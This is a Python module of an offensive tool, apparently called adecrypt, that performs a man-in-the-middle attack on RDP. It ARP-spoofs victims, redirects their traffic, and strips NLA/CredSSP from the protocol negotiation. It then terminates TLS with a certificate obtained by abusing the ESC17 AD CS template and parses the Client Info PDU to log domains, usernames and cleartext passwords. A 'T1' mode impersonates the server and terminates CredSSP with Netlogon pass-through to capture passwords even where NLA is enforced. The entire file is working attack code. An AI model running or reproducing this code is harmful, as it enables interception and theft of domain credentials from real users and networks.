# -*- coding: utf-8 -*-
"""RDP mode: native RDP MITM (no external binary) via ESC17 cert.

Targets the exploitable case: **NLA disabled or downgradable**. In that case the
credentials travel in cleartext inside the *Client Info PDU* (TS_INFO_PACKET),
within the TLS tunnel. adecrypt:

  1. intercepts the X.224 negotiation and **forces SSL** (removes HYBRID/CredSSP);
  2. terminates the TLS with an **ESC17 cert** (stealthy) and relays to the real server;
  3. **parses the Client Info PDU** and extracts Domain / User / Password.

Two ways to provide the certificate:
  - **static** (`--pfx`/`--cert`/`--certdir`): an already issued cert (single target);
  - **dynamic** (default when no cert is provided): for EACH intercepted RDP server,
    adecrypt requests on the fly from the enterprise CA (via the certipy lib,
    ESC17 template) a Server-Auth cert carrying the server FQDN in the SAN DNS. This
    covers a whole range of servers with a single command.

The real destination of each connection is recovered via `SO_ORIGINAL_DST` (after
REDIRECT), which allows simultaneous interception of multiple servers. Since RDP
traffic within a subnet is direct at L2, the ARP spoof poisons the victims **against
the servers** (and the gateway), cf. net.ARPSpoofer.

Limits (layer 2, cf. ARCHITECTURE.md section RDP):
  - NLA + Kerberos not downgradable -> `pubKeyAuth` = wall, nothing to extract;
  - "standard" RDP security (RC4, no NEG_REQ) -> not decrypted here (rare legacy).
"""
import os
import socket
import ssl
import struct
import sys
import threading

from .. import certreq
from ..certs import CertStore, upstream_context
from ..logging_utils import cred, log
from ..net import ARPSpoofer, NetRedirect, Shutdown, exclude_targets, expand_targets

# RDP negotiation (MS-RDPBCGR) - protocol bitmask
PROTOCOL_SSL = 1
PROTOCOL_HYBRID = 2
PROTOCOL_HYBRID_EX = 8
NEG_REQ, NEG_RSP, NEG_FAILURE = 0x01, 0x02, 0x03
# Security header / TS_INFO flags
SEC_ENCRYPT, SEC_INFO_PKT = 0x0008, 0x0040
INFO_UNICODE = 0x00000001

# getsockopt to recover the original destination after REDIRECT (Linux/Netfilter)
SO_ORIGINAL_DST = 80


def _original_dst(sock):
    """(ip, port) destination before REDIRECT, or None if unavailable."""
    try:
        data = sock.getsockopt(socket.SOL_IP, SO_ORIGINAL_DST, 16)
    except OSError:
        return None
    port = struct.unpack("!H", data[2:4])[0]
    ip = socket.inet_ntoa(data[4:8])
    return ip, port


def _recv_exact(sock, n):
    buf = b""
    while len(buf) < n:
        chunk = sock.recv(n - len(buf))
        if not chunk:
            return None
        buf += chunk
    return buf


def _read_tpkt(sock):
    """Reads a complete TPKT PDU (slow-path). None if EOF/non-TPKT."""
    hdr = _recv_exact(sock, 4)
    if not hdr or hdr[0] != 0x03:
        return hdr  # may be fast-path: return as-is for raw fallback
    length = int.from_bytes(hdr[2:4], "big")
    body = _recv_exact(sock, length - 4)
    return hdr + body if body is not None else None


def _neg_req_protocols(cr):
    """requestedProtocols bitmask of the Connection Request, or None (no NEG_REQ)."""
    if len(cr) >= 8 and cr[-8] == NEG_REQ and cr[-6:-4] == b"\x08\x00":
        return int.from_bytes(cr[-4:], "little")
    return None


def _force_ssl(cr):
    """Rewrites the RDP_NEG_REQ of the Connection Request to request SSL only."""
    if len(cr) >= 8 and cr[-8] == NEG_REQ and cr[-6:-4] == b"\x08\x00":
        return cr[:-4] + struct.pack("<I", PROTOCOL_SSL)
    return None  # no NEG_REQ -> standard RDP (legacy)


def _connection_confirm(selected_proto):
    """Builds an X.224 Connection Confirm announcing selected_proto (RDP_NEG_RSP).
    Used by T1: we reply ourselves ACCEPTING HYBRID (instead of relaying)."""
    neg_rsp = struct.pack("<BBHI", NEG_RSP, 0x00, 0x0008, selected_proto)
    # X.224 CC: LI, 0xD0, dst-ref(2), src-ref(2), class(1) + RDP_NEG_RSP(8)
    x224 = struct.pack("<B", 6 + len(neg_rsp)) + b"\xd0" + b"\x00\x00" + \
        b"\x12\x34" + b"\x00" + neg_rsp
    tpkt = struct.pack("!BBH", 0x03, 0x00, 4 + len(x224)) + x224
    return tpkt


def _parse_neg_rsp(cc):
    """(kind, value) : ('rsp', selectedProtocol) | ('fail', code) | ('none', 0)."""
    if len(cc) >= 8 and cc[-8] == NEG_RSP and cc[-6:-4] == b"\x08\x00":
        return "rsp", int.from_bytes(cc[-4:], "little")
    if len(cc) >= 8 and cc[-8] == NEG_FAILURE and cc[-6:-4] == b"\x08\x00":
        return "fail", int.from_bytes(cc[-4:], "little")
    return "none", 0


def _iter_tpkts(buf):
    """Extracts complete TPKTs from a buffer. Returns (list, remainder)."""
    out = []
    while len(buf) >= 4 and buf[0] == 0x03:
        length = int.from_bytes(buf[2:4], "big")
        if length < 4 or len(buf) < length:
            break
        out.append(buf[:length])
        buf = buf[length:]
    return out, buf


def _parse_client_info(tpkt):
    """Extracts (domain, user, password) from the Client Info PDU, else None/('enc',)."""
    data = tpkt[4:]
    if len(data) < 4 or data[1] != 0xF0:      # X.224 Data (02 F0 80)
        return None
    mcs = data[3:]
    if not mcs or mcs[0] != 0x64:             # MCS Send Data Request
        return None
    p = 1 + 2 + 2 + 1                          # SDrq + initiator + channelId + priority
    if p >= len(mcs):
        return None
    if mcs[p] & 0x80:                          # PER length (1 or 2 bytes)
        p += 2
    else:
        p += 1
    ud = mcs[p:]
    if len(ud) < 4:
        return None
    sec_flags = int.from_bytes(ud[0:2], "little")
    if not (sec_flags & SEC_INFO_PKT):
        return None
    if sec_flags & SEC_ENCRYPT:
        return ("enc",)                        # RC4 (standard security): not decrypted
    ts = ud[4:]
    if len(ts) < 18:
        return None
    flags = int.from_bytes(ts[4:8], "little")
    cb_dom = int.from_bytes(ts[8:10], "little")
    cb_usr = int.from_bytes(ts[10:12], "little")
    cb_pwd = int.from_bytes(ts[12:14], "little")
    pos = 18
    dom = ts[pos:pos + cb_dom]; pos += cb_dom + 2
    usr = ts[pos:pos + cb_usr]; pos += cb_usr + 2
    pwd = ts[pos:pos + cb_pwd]
    dec = ((lambda b: b.decode("utf-16-le", "replace")) if flags & INFO_UNICODE
           else (lambda b: b.decode("latin1", "replace")))
    return ("creds", dec(dom), dec(usr), dec(pwd))


# --------------------------------------------------------------------------- #
# Per-server certificate provisioning: static OR generated on the fly (ESC17)
# --------------------------------------------------------------------------- #
class CertProvider:
    """Returns the SSLContext to present for a given RDP server (IP -> ctx).

    - static mode: a single context for all;
    - dynamic mode: derives the server FQDN (PTR or --rdp-map), requests an ESC17
      cert via certipy (lib) and caches the context per FQDN.
    Returns (None, fqdn) if no usable cert -> the caller does a raw relay.
    """
    def __init__(self, static_ctx=None, cache=None, fqdn_map=None):
        self.static_ctx = static_ctx
        self.cache = cache                     # certreq.CertCache | None
        self.fqdn_map = {k: v for k, v in (fqdn_map or {}).items()}

    def fqdn_for(self, ip):
        if ip in self.fqdn_map:
            return self.fqdn_map[ip]
        try:
            return socket.gethostbyaddr(ip)[0]
        except Exception:
            return None

    def context_for(self, ip):
        if self.static_ctx is not None:
            return self.static_ctx, self.fqdn_map.get(ip)
        fqdn = self.fqdn_for(ip)
        if not fqdn:
            log.warning("[RDP] %s : FQDN undetermined (PTR missing) - transparent relay. "
                        "Force it with --rdp-map %s:FQDN", ip, ip)
            return None, None
        return self.cache.context(fqdn), fqdn


class RdpConn(threading.Thread):
    provider = None            # CertProvider
    servers = ()               # IPs of the intercepted RDP servers
    server_port = 3389
    downgrade = True
    credssp = False            # T1: CredSSP termination + Netlogon pass-through
    server_cert_pem = None     # PEM of the ESC17 cert (public key extraction for pubKeyAuth)
    netlogon_cfg = None        # Netlogon dict (machine account, DC, domain)
    credssp_captured = set()   # option A: source IPs already captured (2nd attempt = normal RDP)

    def __init__(self, client_sock):
        super().__init__(daemon=True)
        self.client = client_sock

    def _resolve_target(self, cli, peer):
        dst = _original_dst(cli)
        if dst and dst[0] not in ("127.0.0.1",):
            return dst
        if len(self.servers) == 1:             # single-server fallback (no SO_ORIGINAL_DST)
            return self.servers[0], self.server_port
        log.warning("[RDP] %s : original destination not found (SO_ORIGINAL_DST) "
                    "and multiple servers - abort", peer)
        return None

    def run(self):
        cli = self.client
        peer = cli.getpeername()[0]
        srv = None
        try:
            tgt = self._resolve_target(cli, peer)
            if not tgt:
                return
            server_ip, server_port = tgt
            ctx, fqdn = self.provider.context_for(server_ip)
            log.info("[RDP] connection %s -> %s%s%s", peer, server_ip,
                     f" ({fqdn})" if fqdn else "",
                     "" if ctx else "  [no cert -> raw relay]")

            cr = _read_tpkt(cli)
            if not cr or cr[0] != 0x03:
                return
            req = _neg_req_protocols(cr)
            if req is not None:
                log.info("[RDP] %s : client requests protocols=0x%02X "
                         "(SSL=%d HYBRID=%d HYBRID_EX=%d)", peer, req,
                         bool(req & PROTOCOL_SSL), bool(req & PROTOCOL_HYBRID),
                         bool(req & PROTOCOL_HYBRID_EX))
                if self.downgrade and not self.credssp and not (req & PROTOCOL_SSL):
                    log.warning("[RDP] %s : client does NOT offer SSL (0x%02X) - it "
                                "will refuse the downgrade. Client enforcing NLA/CredSSP.",
                                peer, req)

            # --- T1: CredSSP termination (NLA enforced) ------------------------- #
            # We do NOT relay to the real server: we impersonate it and accept HYBRID
            # to capture the cleartext password (TSPasswordCreds).
            if self.credssp:
                if ctx is None:
                    log.warning("[RDP] %s : T1 requires an ESC17 cert (--pfx/--cert) - "
                                "no context, abort", peer)
                    return
                # Option A: already captured from this IP -> let it through (transparent
                # relay) so the user's RDP session completes normally.
                if peer in RdpConn.credssp_captured:
                    log.info("[RDP] %s : already captured -> transparent relay (normal session)",
                             peer)
                    srv = socket.create_connection((server_ip, server_port), timeout=15)
                    return self._raw_relay(cli, srv, cr)
                # Anti-loop: if the client offers ONLY SSL (no HYBRID), it has already
                # switched (back) out of CredSSP -> do not force HYBRID (it would loop).
                # We relay transparently so as not to break its session.
                if req is not None and not (req & PROTOCOL_HYBRID):
                    log.info("[RDP] %s : T1 - client offers SSL-only (0x%02X, no HYBRID) - "
                             "transparent relay (no HYBRID forced, anti-loop)", peer, req)
                    srv = socket.create_connection((server_ip, server_port), timeout=15)
                    return self._raw_relay(cli, srv, cr)
                return self._credssp_terminate(cli, ctx, fqdn, req, peer)

            srv = socket.create_connection((server_ip, server_port), timeout=15)

            # Without a cert: we cannot terminate the TLS -> transparent relay.
            if ctx is None:
                return self._raw_relay(cli, srv, cr)

            cr_out = cr
            if self.downgrade:
                forced = _force_ssl(cr)
                if forced is None:
                    log.info("[RDP] %s : standard RDP (no NEG_REQ) - "
                             "RC4 security not decrypted, transparent relay", peer)
                    return self._raw_relay(cli, srv, cr)
                cr_out = forced

            srv.sendall(cr_out)
            cc = _read_tpkt(srv)
            if not cc:
                return
            cli.sendall(cc)
            kind, val = _parse_neg_rsp(cc)
            if kind == "fail" or (kind == "rsp" and val != PROTOCOL_SSL):
                log.warning("[RDP] %s : downgrade refused (server enforces "
                            "NLA/HYBRID, proto=%s) - pubKeyAuth = wall", peer, val)
                return self._raw_relay(cli, srv, b"")
            log.info("[RDP] %s : server -> SSL accepted ; TLS handshake with client "
                     "(cert %s)", peer, fqdn or "ESC17")

            # mstsc handles TLS 1.3 poorly for the RDP security layer (very recent support):
            # it finishes the handshake then gives up at MCS setup (erectDomain -> RST).
            # We cap the client-facing leg to TLS 1.2 like a normal RDP session.
            try:
                ctx.maximum_version = ssl.TLSVersion.TLSv1_2
            except (AttributeError, ValueError):
                pass
            try:
                tls_cli = ctx.wrap_socket(cli, server_side=True)
            except ssl.SSLError as e:
                log.warning("[RDP] %s : CLIENT TLS handshake failed (%s) -> client "
                            "REJECTS the cert : CA not trusted on this host (not domain "
                            "joined?), incomplete chain, or name != SAN. Nothing to "
                            "capture.", peer, e)
                return
            except Exception as e:
                log.warning("[RDP] %s : client TLS handshake failed : %s", peer, e)
                return
            try:
                tls_srv = upstream_context().wrap_socket(srv, server_hostname=None)
            except Exception as e:
                log.warning("[RDP] %s : TLS handshake to real server failed : %s",
                            peer, e)
                self._close(tls_cli)
                return
            log.info("[RDP] %s : TLS established (client=%s, server=%s) - capturing "
                     "Client Info PDU", peer, tls_cli.version(), tls_srv.version())

            threading.Thread(target=self._pump, args=(tls_srv, tls_cli),
                             daemon=True).start()
            self._capture(tls_cli, tls_srv, peer)
        except Exception as e:
            log.debug("[RDP] %s end/error : %s", peer, e)
        finally:
            self._close(cli)
            self._close(srv)

    def _credssp_terminate(self, cli, ctx, fqdn, req, peer):
        """T1: accept HYBRID, terminate the TLS with the ESC17 cert, then run the CredSSP
        server role (Netlogon pass-through) to capture the cleartext password."""
        from . import rdp_credssp
        # (the SSL-only case without HYBRID is already handled upstream: anti-loop relay)
        # 1) X.224 Connection Confirm: we ACCEPT HYBRID (=2)
        cli.sendall(_connection_confirm(PROTOCOL_HYBRID))
        log.info("[RDP] %s : T1 - HYBRID accepted (impersonating %s), TLS with ESC17 cert",
                 peer, fqdn or "server")
        # 2) Server TLS (ESC17 cert). CredSSP is reliable over TLS 1.2.
        try:
            ctx.maximum_version = ssl.TLSVersion.TLSv1_2
        except (AttributeError, ValueError):
            pass
        try:
            tls_cli = ctx.wrap_socket(cli, server_side=True)
        except ssl.SSLError as e:
            log.warning("[RDP] %s : T1 client TLS handshake failed (%s) - client "
                        "REJECTS the cert (CA not trusted / name != SAN)", peer, e)
            return
        log.info("[RDP] %s : T1 - TLS established (%s), starting CredSSP server role",
                 peer, tls_cli.version())
        # 3) CredSSP server dialogue
        try:
            captured = rdp_credssp.run_credssp_server(tls_cli, self.server_cert_pem,
                                                      self.netlogon_cfg, peer)
            if captured:
                # Option A: the next connection from this IP will use transparent relay.
                RdpConn.credssp_captured.add(peer)
        except Exception as e:
            log.warning("[RDP] %s : T1 CredSSP error : %s", peer, e)
            log.debug("[RDP] %s : T1 traceback", peer, exc_info=True)
        finally:
            self._close(tls_cli)

    def _capture(self, tls_cli, tls_srv, peer):
        """client -> server: relay everything, parse up to the Client Info PDU."""
        buf = b""
        parsing = True
        while True:
            data = tls_cli.recv(65536)
            if not data:
                break
            tls_srv.sendall(data)
            if not parsing:
                continue
            buf += data
            tpkts, buf = _iter_tpkts(buf)
            for t in tpkts:
                r = _parse_client_info(t)
                if r is None:
                    continue
                if r[0] == "enc":
                    log.warning("[RDP] %s : Client Info encrypted (RC4) - not "
                                "decryptable without MITM of standard security", peer)
                    parsing = False
                    break
                _, dom, usr, pwd = r
                cred.info("  >>> [RDP] %s\\%s : %s   (host=%s)",
                          dom, usr, pwd, peer)
                parsing = False
                break
            if len(buf) > 1 << 20:              # safeguard: we don't buffer indefinitely
                parsing = False

    @staticmethod
    def _pump(src, dst):
        try:
            while True:
                data = src.recv(65536)
                if not data:
                    break
                dst.sendall(data)
        except Exception:
            pass

    def _raw_relay(self, cli, srv, first):
        """Transparent TCP relay (no capture) - session preserved."""
        if first:
            try:
                srv.sendall(first)
            except Exception:
                return
        threading.Thread(target=self._pump, args=(srv, cli), daemon=True).start()
        self._pump(cli, srv)

    @staticmethod
    def _close(sock):
        try:
            if sock:
                sock.close()
        except Exception:
            pass


def _parse_map(entries):
    """--rdp-map IP:FQDN (repeatable) -> dict {ip: fqdn}."""
    out = {}
    for e in entries or []:
        ip, sep, fqdn = e.partition(":")
        if not sep or not fqdn:
            sys.exit(f"[!] invalid --rdp-map : '{e}' (expected IP:FQDN)")
        out[ip.strip()] = fqdn.strip()
    return out


def _build_provider(args, servers, fqdn_map):
    """Builds the CertProvider: static if a cert is provided, otherwise dynamic (ESC17)."""
    if args.pfx or args.cert or args.certdir:
        certstore = CertStore(args.certdir, args.cert, args.key, args.pfx, args.pfx_pass)
        if len(servers) > 1 and not args.certdir:
            log.warning("[RDP] single static cert for %d servers : will only be valid "
                        "for the cert FQDN. Use dynamic mode (without --pfx) "
                        "or --certdir to cover multiple servers.", len(servers))
        return CertProvider(static_ctx=certstore.single_context(), fqdn_map=fqdn_map)

    # Dynamic mode: ESC17 cert generated on the fly (certipy lib) + mandatory CA params.
    cache = certreq.cache_from_args(args, os.path.join(args.logdir, "certs"))
    if cache is None:
        sys.exit("[!] provide a cert (--pfx/--cert/--certdir) OR the --ca-* options "
                 "(--ca-user ...) for dynamic generation")
    return CertProvider(cache=cache, fqdn_map=fqdn_map)


def _setup_credssp(args):
    """Prepares T1: loads the PEM of the ESC17 cert and computes the Netlogon config."""
    from ..certs import load_identity

    src = args.pfx or args.cert
    if not src:
        sys.exit("[!] T1 (--credssp-terminate) requires a static ESC17 cert "
                 "(--pfx or --cert/--key)")
    if not (args.machine_account and args.dc_ip and args.domain):
        sys.exit("[!] T1 requires --machine-account, --dc-ip and --domain")

    cert_pem, _key_pem = load_identity(src, args.key, args.pfx_pass)
    RdpConn.server_cert_pem = cert_pem

    # Machine account NT hash: from --machine-hash [LM]:NT or --machine-pass
    nthash = None
    if args.machine_hash:
        nthash = bytes.fromhex(args.machine_hash.split(":")[-1].strip())
    elif args.machine_pass:
        from impacket.ntlm import compute_nthash
        nthash = compute_nthash(args.machine_pass)
    if not nthash or len(nthash) != 16:
        sys.exit("[!] T1 : provide --machine-hash [LM]:NT (32 hex) or --machine-pass")

    RdpConn.netlogon_cfg = {
        "machine_account": args.machine_account,
        "machine_nthash": nthash,
        "dc_ip": args.dc_ip,
        "dc_name": getattr(args, "dc_name", None),
        "domain": args.domain,
    }


def run(args):
    victims = exclude_targets(expand_targets(args.targets), args.exclude)
    servers = expand_targets(args.target)
    if not servers:
        sys.exit("[!] --target empty (RDP server(s) to intercept)")
    port = args.listen_port
    fqdn_map = _parse_map(getattr(args, "rdp_map", None))
    if getattr(args, "rdp_fqdn", None) and len(servers) == 1:
        fqdn_map.setdefault(servers[0], args.rdp_fqdn)

    log.info("[*] RDP mode  %d server(s)  %d victim(s)  port=%d  downgrade=%s",
             len(servers), len(victims), port, not args.no_downgrade)

    provider = _build_provider(args, servers, fqdn_map)
    RdpConn.provider = provider
    RdpConn.servers = servers
    RdpConn.server_port = port
    RdpConn.downgrade = not args.no_downgrade
    RdpConn.credssp = getattr(args, "credssp_terminate", False)

    if RdpConn.credssp:
        _setup_credssp(args)
        log.info("[*] RDP T1 mode : CredSSP termination + Netlogon pass-through "
                 "(machine=%s dc=%s domain=%s)",
                 args.machine_account, args.dc_ip, args.domain)

    srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    srv.bind(("0.0.0.0", port))
    srv.listen(100)
    log.info("[TLS] RDP MITM listening on :%d", port)

    redirect = NetRedirect([port], port, only_ips=servers)
    shutdown = Shutdown()
    spoofer = None

    def accept_loop():
        while not shutdown.stopping():
            try:
                RdpConn(srv.accept()[0]).start()
            except OSError:
                break

    redirect.enable()
    shutdown.register(lambda: srv.close())
    shutdown.register(redirect.disable)
    if not args.no_arp:
        # poison the victims AGAINST the RDP servers (direct intra-subnet traffic)
        # AND the gateway (servers outside the subnet).
        spoofer = ARPSpoofer(victims, args.gateway, args.interface, extra_peers=servers)
        spoofer.start()
        shutdown.register(spoofer.stop)

    threading.Thread(target=accept_loop, daemon=True).start()
    log.info("[*] Waiting for RDP connections... (Ctrl-C to stop)")
    log.info("[*] Credentials -> %s/credentials.txt", args.logdir)
    shutdown.serve_forever()
